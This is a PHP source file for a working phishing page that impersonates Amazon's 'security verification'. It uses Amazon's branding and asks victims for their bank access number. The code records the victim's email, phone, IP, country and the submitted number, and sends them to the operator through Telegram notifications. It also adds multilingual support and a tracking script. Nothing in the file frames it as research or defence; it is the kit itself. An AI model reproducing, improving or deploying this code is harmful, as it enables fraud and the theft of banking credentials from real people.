<?php
/**
 * Amazon Style Access Number Page - Modern bright theme with translations
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? '';
$geoData = $detection['geoData'];

$dirAttr = $isRtl ? 'rtl' : 'ltr';
$flipArrow = $isRtl ? 'transform: scaleX(-1);' : '';

require_once __DIR__ . '/../includes/tracker.php';

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('sendTelegramNotification')) {
        $message = "🔢 <b>Amazon Access Number Page</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        if ($phone) $message .= "📱 Phone: <code>{$phone}</code>\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $accessNumber = sanitize($_POST['access_number'] ?? '');
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('saveLog')) {
        saveLog([
            'type' => 'access_number_verification',
            'email' => $email,
            'phone' => $phone,
            'access_number' => $accessNumber,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'page' => 'amazon_access_number',
        ]);
    }
    if (function_exists('sendTelegramNotification')) {
        $message = "✅ <b>Amazon Access Number Submitted</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        $message .= "🔢 Access Number: <code>{$accessNumber}</code>\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon - <?= htmlspecialchars($t['secureVerification'] ?? 'Security Verification') ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Amazon Ember', Arial, sans-serif; 
            background: #fff; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        .header {
            border-bottom: 1px solid #e7e7e7;
            padding: 16px 20px;
            text-align: center;
        }
        .logo {
            display: inline-flex;
            align-items: center;
        }
        .logo-text {
            color: #0F1111;
            font-size: 28px;
            font-weight: 700;
        }
        .logo-arrow {
            width: 50px;
            height: 18px;
            margin-top: 14px;
            <?= $isRtl ? 'margin-right: 2px;' : 'margin-left: 2px;' ?>
            <?= $flipArrow ?>
        }
        .main {
            flex: 1;
            display: flex;
            justify-content: center;
            padding: 30px 20px;
        }
        .card {
            width: 100%;
            max-width: 420px;
            border: 1px solid #D5D9D9;
            border-radius: 8px;
            padding: 30px;
        }
        .badge {
            display: inline-flex;
            align-items: center;
            gap: 6px;
            background: #F0F2F2;
            color: #0F1111;
            font-size: 11px;
            font-weight: 700;
            padding: 6px 12px;
            border-radius: 4px;
            margin-bottom: 20px;
        }
        .badge svg {
            width: 14px;
            height: 14px;
            color: #FF9900;
        }
        .title {
            font-size: 24px;
            font-weight: 400;
            color: #0F1111;
            margin-bottom: 10px;
        }
        .subtitle {
            color: #565959;
            font-size: 14px;
            margin-bottom: 25px;
            line-height: 1.5;
        }
        .info-box {
            background: #FEF8F2;
            border: 1px solid #FBD8B4;
            border-radius: 8px;
            padding: 15px;
            margin-bottom: 25px;
        }
        .info-box h4 {
            font-size: 13px;
            font-weight: 700;
            color: #0F1111;
            margin-bottom: 8px;
            display: flex;
            align-items: center;
            gap: 6px;
        }
        .info-box p {
            font-size: 12px;
            color: #0F1111;
            line-height: 1.5;
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-group label {
            display: block;
            font-size: 13px;
            font-weight: 700;
            color: #0F1111;
            margin-bottom: 5px;
        }
        .form-group input {
            width: 100%;
            padding: 12px;
            border: 1px solid #888;
            border-radius: 4px;
            font-size: 18px;
            text-align: center;
            letter-spacing: 4px;
            font-weight: 600;
            direction: ltr;
        }
        .form-group input:focus {
            border-color: #e77600;
            box-shadow: 0 0 0 3px rgba(243,186,47,0.5);
            outline: none;
        }
        .btn {
            width: 100%;
            padding: 12px;
            background: #FFD814;
            border: 1px solid #FCD200;
            border-radius: 8px;
            font-size: 14px;
            font-weight: 500;
            color: #0F1111;
            cursor: pointer;
        }
        .btn:hover {
            background: #F7CA00;
        }
        .btn:disabled {
            background: #F0F2F2;
            border-color: #D5D9D9;
            color: #565959;
            cursor: not-allowed;
        }
        .help {
            text-align: center;
            margin-top: 15px;
            font-size: 13px;
        }
        .help a {
            color: #0066c0;
            text-decoration: none;
        }
        .help a:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .secure {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            color: #067D62;
            font-size: 12px;
            margin-top: 25px;
            padding-top: 20px;
            border-top: 1px solid #e7e7e7;
        }
        .footer {
            border-top: 1px solid #e7e7e7;
            margin-top: auto;
            text-align: center;
            padding: 20px;
        }
        .footer-links {
            display: flex;
            justify-content: center;
            gap: 24px;
            font-size: 11px;
            margin-bottom: 8px;
        }
        .footer-links a {
            color: #0066c0;
            text-decoration: none;
        }
        .footer-copy {
            font-size: 11px;
            color: #555;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">
            <span class="logo-text">amazon</span>
            <svg class="logo-arrow" viewBox="0 0 50 18" fill="#FF9900">
                <path d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z"/>
            </svg>
        </div>
    </div>
    
    <div class="main">
        <div class="card">
            <div class="badge">
                <svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <?= htmlspecialchars($t['secureVerification'] ?? 'SECURITY VERIFICATION') ?>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['enterAccessNumber'] ?? 'Enter Access Number') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['accessNumberDesc'] ?? 'For your security, please enter your bank access number to verify this transaction.') ?></p>
            
            <div class="info-box">
                <h4>ℹ️ <?= htmlspecialchars($t['dontHaveAccessNumber'] ?? 'Where to find your Access Number') ?></h4>
                <p><?= htmlspecialchars($t['accessNumberDesc'] ?? 'Your Access Number is provided by your bank for secure online transactions. Check your banking app or contact your bank for assistance.') ?></p>
            </div>
            
            <form method="POST">
                <div class="form-group">
                    <label><?= htmlspecialchars($t['accessNumber'] ?? 'Access Number') ?></label>
                    <input type="text" name="access_number" id="accessInput" placeholder="<?= htmlspecialchars($t['verificationCode'] ?? 'Enter number') ?>" inputmode="numeric" autocomplete="off" autofocus>
                </div>
                
                <button type="submit" class="btn" id="submitBtn" disabled><?= htmlspecialchars($t['verifyAndContinue'] ?? 'Verify & Continue') ?></button>
            </form>
            
            <p class="help"><?= htmlspecialchars($t['needHelp'] ?? 'Need help?') ?> <a href="#"><?= htmlspecialchars($t['contactSupport'] ?? 'Contact Amazon Support') ?></a></p>
            
            <div class="secure">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <span><?= htmlspecialchars($t['secureVerification'] ?? 'Amazon secure verification') ?></span>
            </div>
        </div>
    </div>
    
    <div class="footer">
        <div class="footer-links">
            <a href="#"><?= htmlspecialchars($t['conditionsOfUse'] ?? 'Conditions of Use') ?></a>
            <a href="#"><?= htmlspecialchars($t['privacyNotice'] ?? 'Privacy Notice') ?></a>
            <a href="#"><?= htmlspecialchars($t['help'] ?? 'Help') ?></a>
        </div>
        <p class="footer-copy">© 1996-2026, Amazon.com, Inc.</p>
    </div>
    
    <script>
        const input = document.getElementById('accessInput');
        const btn = document.getElementById('submitBtn');
        
        input.addEventListener('input', (e) => {
            e.target.value = e.target.value.replace(/[^0-9]/g, '');
            btn.disabled = e.target.value.length < 1;
        });
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
